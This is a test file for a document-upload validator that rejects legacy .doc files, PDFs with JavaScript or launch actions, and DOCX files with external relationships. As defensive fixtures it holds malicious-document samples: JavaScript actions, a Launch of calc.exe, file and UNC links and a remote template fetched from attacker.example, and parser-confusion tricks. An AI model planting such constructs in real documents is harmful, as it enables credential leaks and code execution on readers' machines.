import assert from "node:assert/strict";
import { test } from "node:test";
import { crc32, inflateSync } from "node:zlib";
import { validDocument } from "../src/lib/files/validate.ts";

const docxMime = "application/vnd.openxmlformats-officedocument.wordprocessingml.document";

// A well-formed legacy Word file (CFB with a WordDocument stream starting 0xECA5), deflated.
const legacyDoc = inflateSync(Buffer.from("eJzt1UFqwkAUxvF/olZjN9qFi6w8g6G6K120G5e66AFawY0GJC56nC56AE/SHkH3vUIzJcmkhCxKBCFVvh98hBl4vGEG8j4/+vu3nX+g5I4GsfG4Kuw5gJsvetk6SWyMybeNnJVvY0xs0wRakL55G+gAHtC1b6woymVlRkhIxJBH1kRseC2Pgj8NaDn5v8SpWHMN3P/OlDlLAgIiptwe1Ttxg5v2d+3sqVrXtN8nQja88EDIM1tWLNJ7qMq3/XNVahpk8/NUju1f9PV+unOIiIiIiIiIyP80GY1HdZ9B6vMDVPTO3A==", "base64"));

test(".doc uploads are no longer accepted", async () => {
  assert.equal(legacyDoc.subarray(0, 8).toString("hex"), "d0cf11e0a1b11ae1");
  assert.equal(await validDocument(legacyDoc, "application/msword", "cv.doc"), false);
});

// One-page PDF; `page` and `catalog` are extra dictionary entries, `extra` extra objects from 4 0.
const pdf = ({ catalog = "", page = "", extra = [] } = {}) => Buffer.from([
  "%PDF-1.7",
  `1 0 obj\n<< /Type /Catalog /Pages 2 0 R ${catalog} >>\nendobj`,
  "2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj",
  `3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] ${page} >>\nendobj`,
  ...extra.map((body, i) => `${i + 4} 0 obj\n${body}\nendobj`),
  "trailer\n<< /Root 1 0 R >>\n%%EOF\n",
].join("\n"), "latin1");
const js = "<< /S /JavaScript /JS (app.alert(1)) >>";

test("PDFs with active content outside the catalog are rejected", async () => {
  assert.equal(await validDocument(pdf(), "application/pdf", "cv.pdf"), true);
  assert.equal(await validDocument(pdf({ page: `/AA << /O ${js} >>` }), "application/pdf", "cv.pdf"), false);
  assert.equal(await validDocument(pdf({ catalog: "/AcroForm << /Fields [] >>" }), "application/pdf", "cv.pdf"), false);
  const link = (action) => pdf({ page: "/Annots [4 0 R]", extra: [`<< /Type /Annot /Subtype /Link /Rect [0 0 10 10] ${action} >>`] });
  assert.equal(await validDocument(link("/Border [0 0 0]"), "application/pdf", "cv.pdf"), true);
  assert.equal(await validDocument(link(`/A ${js}`), "application/pdf", "cv.pdf"), false);
  assert.equal(await validDocument(link(`/AA << /E ${js} >>`), "application/pdf", "cv.pdf"), false);
  // Links and named navigation are ordinary CV content; other action types and chains are not.
  assert.equal(await validDocument(link("/A << /S /URI /URI (https://www.linkedin.com/in/x) >>"), "application/pdf", "cv.pdf"), true);
  assert.equal(await validDocument(link("/A << /S /Named /N /NextPage >>"), "application/pdf", "cv.pdf"), true);
  // A link may only open the web or mail: no script, file or UNC targets.
  assert.equal(await validDocument(link("/A << /S /URI /URI <6d61696c746f3a6140622e6578616d706c65> >>"), "application/pdf", "cv.pdf"), true);
  for (const uri of ["(javascript:app.alert\\(1\\))", "(file://attacker.example/share/x)", "(\\\\\\\\attacker.example\\\\x)", "(x.example)", "/https://x.example"]) {
    assert.equal(await validDocument(link(`/A << /S /URI /URI ${uri} >>`), "application/pdf", "cv.pdf"), false, uri);
  }
  assert.equal(await validDocument(link("/A << /S /Launch /F (calc.exe) >>"), "application/pdf", "cv.pdf"), false);
  assert.equal(await validDocument(link("/A << /S /SubmitForm /F (https://attacker.example) >>"), "application/pdf", "cv.pdf"), false);
  assert.equal(await validDocument(link("/A 5 0 R"), "application/pdf", "cv.pdf"), false);
  assert.equal(await validDocument(link(`/A << /S /URI /URI (https://x.example) /Next ${js} >>`), "application/pdf", "cv.pdf"), false);
  // Bookmarks: a /Dest is fine, an action on the second sibling of the first child is not.
  const outline = (action) => pdf({ catalog: "/Outlines 4 0 R", extra: ["<< /Type /Outlines /First 5 0 R /Count 2 >>", "<< /Title (a) /Parent 4 0 R /Dest [3 0 R /Fit] /Next 6 0 R >>", `<< /Title (b) /Parent 4 0 R ${action} >>`] });
  assert.equal(await validDocument(outline("/Dest [3 0 R /Fit]"), "application/pdf", "cv.pdf"), true);
  assert.equal(await validDocument(outline(`/A ${js}`), "application/pdf", "cv.pdf"), false);
  assert.equal(await validDocument(outline("/A << /S /GoTo /D [3 0 R /Fit] >>"), "application/pdf", "cv.pdf"), true);
  assert.equal(await validDocument(outline("/A << /S /GoToR /F (other.pdf) /D [0 /Fit] >>"), "application/pdf", "cv.pdf"), false);
  assert.equal(await validDocument(outline(`/AA << /E ${js} >>`), "application/pdf", "cv.pdf"), false);
  // Viewers render an untyped dict with /Contents in Kids as a page; pdf-lib's getPages() skips it.
  const untyped = Buffer.from(pdf({ extra: ["<< /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 5 0 R " + `/AA << /O ${js} >> >>`, "<< /Length 0 >>\nstream\n\nendstream"] }).toString("latin1").replace("/Kids [3 0 R] /Count 1", "/Kids [3 0 R 4 0 R] /Count 2"), "latin1");
  assert.equal(await validDocument(untyped, "application/pdf", "cv.pdf"), false);
});

// Minimal zip writer with stored (uncompressed) entries.
const zip = (files) => {
  const local = [];
  const central = [];
  let offset = 0;
  for (const [name, text] of Object.entries(files)) {
    const nameBytes = Buffer.from(name);
    const data = Buffer.from(text);
    const head = Buffer.alloc(30);
    head.writeUInt32LE(0x04034b50, 0);
    head.writeUInt16LE(20, 4);
    head.writeUInt32LE(crc32(data), 14);
    head.writeUInt32LE(data.length, 18);
    head.writeUInt32LE(data.length, 22);
    head.writeUInt16LE(nameBytes.length, 26);
    local.push(head, nameBytes, data);
    const dir = Buffer.alloc(46);
    dir.writeUInt32LE(0x02014b50, 0);
    dir.writeUInt16LE(20, 4);
    dir.writeUInt16LE(20, 6);
    dir.writeUInt32LE(crc32(data), 16);
    dir.writeUInt32LE(data.length, 20);
    dir.writeUInt32LE(data.length, 24);
    dir.writeUInt16LE(nameBytes.length, 28);
    dir.writeUInt32LE(offset, 42);
    central.push(dir, nameBytes);
    offset += 30 + nameBytes.length + data.length;
  }
  const dirBytes = Buffer.concat(central);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(Object.keys(files).length, 8);
  end.writeUInt16LE(Object.keys(files).length, 10);
  end.writeUInt32LE(dirBytes.length, 12);
  end.writeUInt32LE(offset, 16);
  return Buffer.concat([...local, dirBytes, end]);
};

const docx = {
  "[Content_Types].xml": `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/word/document.xml" ContentType="${docxMime}.main+xml"/></Types>`,
  "_rels/.rels": `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>`,
  "word/document.xml": `<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body/></w:document>`,
};

test("DOCX files with external relationships are rejected", async () => {
  assert.equal(await validDocument(zip(docx), docxMime, "cv.docx"), true);
  const external = `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://attacker.example/t.dotm" targetmode="external"/></Relationships>`;
  assert.equal(await validDocument(zip({ ...docx, "word/_rels/settings.xml.rels": external }), docxMime, "cv.docx"), false);
  // Encodings the regex cannot read: a character reference and UTF-16.
  const hidden = external.replace('targetmode="external"', 'TargetMode="&#69;xternal"');
  assert.equal(await validDocument(zip({ ...docx, "word/_rels/settings.xml.rels": hidden }), docxMime, "cv.docx"), false);
  const utf16 = Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(external.replace('version="1.0"', 'version="1.0" encoding="UTF-16"'), "utf16le")]);
  assert.equal(await validDocument(zip({ ...docx, "word/_rels/settings.xml.rels": utf16 }), docxMime, "cv.docx"), false);
});

const rels = (...items) => `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">${items.join("")}</Relationships>`;
const rel = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/";
const docxWith = (xml) => validDocument(zip({ ...docx, "word/_rels/document.xml.rels": xml }), docxMime, "cv.docx");

test("DOCX hyperlinks are the only external relationship accepted", async () => {
  assert.equal(await docxWith(rels(`<Relationship Id="rId5" Type="${rel}hyperlink" Target="https://www.linkedin.com/in/x" TargetMode="External"/>`)), true);
  assert.equal(await docxWith(rels(`<Relationship Id="rId5" Type="${rel}hyperlink" Target=" MAILTO:a@b.example" TargetMode="External"/>`)), true);
  // Word sends NTLM credentials to file: and UNC targets; script schemes have no place in a CV.
  for (const target of ["file://attacker.example/share/x", "\\\\attacker.example\\x", "javascript:alert(1)", "x.example"]) {
    assert.equal(await docxWith(rels(`<Relationship Id="rId5" Type="${rel}hyperlink" Target="${target}" TargetMode="External"/>`)), false, target);
  }
  // A hyperlink-typed relationship outside a content part (here a template slot), or a look-alike Type.
  const template = rels(`<Relationship Id="rId1" Type="${rel}hyperlink" Target="https://attacker.example/t.dotm" TargetMode="External"/>`);
  assert.equal(await validDocument(zip({ ...docx, "word/_rels/settings.xml.rels": template }), docxMime, "cv.docx"), false);
  assert.equal(await docxWith(rels(`<Relationship Id="rId5" Type="https://attacker.example/hyperlink" Target="https://x.example" TargetMode="External"/>`)), false);
  // Attribute order, quote style and spaces around = vary; strict OOXML uses another namespace.
  assert.equal(await docxWith(rels(`<Relationship TargetMode = 'External' Target='https://x.example' Type = 'http://purl.oclc.org/ooxml/officeDocument/relationships/hyperlink' Id='rId6' />`)), true);
  assert.equal(await docxWith(rels(`<Relationship Id="rId5" Type="${rel}hyperlink" Target="https://x.example" TargetMode="External"/>`, `<Relationship Id="rId6" Type="${rel}oleObject" Target="file://attacker.example/x.bin" TargetMode="External"/>`)), false);
  for (const type of ["frame", "subDocument", "image"]) {
    assert.equal(await docxWith(rels(`<Relationship Id="rId6" Type="${rel}${type}" Target="http://attacker.example/x" TargetMode="External"/>`)), false, type);
  }
  // Tricks that make a non-hyperlink look like one to a careless parser.
  assert.equal(await docxWith(rels(`<Relationship Id="rId6" Type="${rel}hyperlink" Type="${rel}oleObject" Target="http://attacker.example/x" TargetMode="External"/>`)), false);
  assert.equal(await docxWith(rels(`<Relationship Id="rId6" Type="${rel}oleObject" Target="a' Type='${rel}hyperlink" TargetMode="External"/>`)), false);
  assert.equal(await docxWith(rels(`<Relationship Id="rId6" Target="http://attacker.example/x>" Type="${rel}hyperlink" TargetMode="External" Type="${rel}oleObject"/>`)), false);
  // A quote mismatch cut short by `>`: the leftover text must make the element unparseable, not ignored.
  assert.equal(await docxWith(rels(`<Relationship Id="rId6" Target='x" Type="${rel}hyperlink" TargetMode="External" y>' Type="${rel}oleObject" Id2="z"/>`)), false);
  assert.equal(await docxWith(rels(`<pr:Relationship xmlns:pr="http://schemas.openxmlformats.org/package/2006/relationships" Id="rId6" Type="${rel}oleObject" Target="http://attacker.example/x" TargetMode="External"/>`)), false);
});
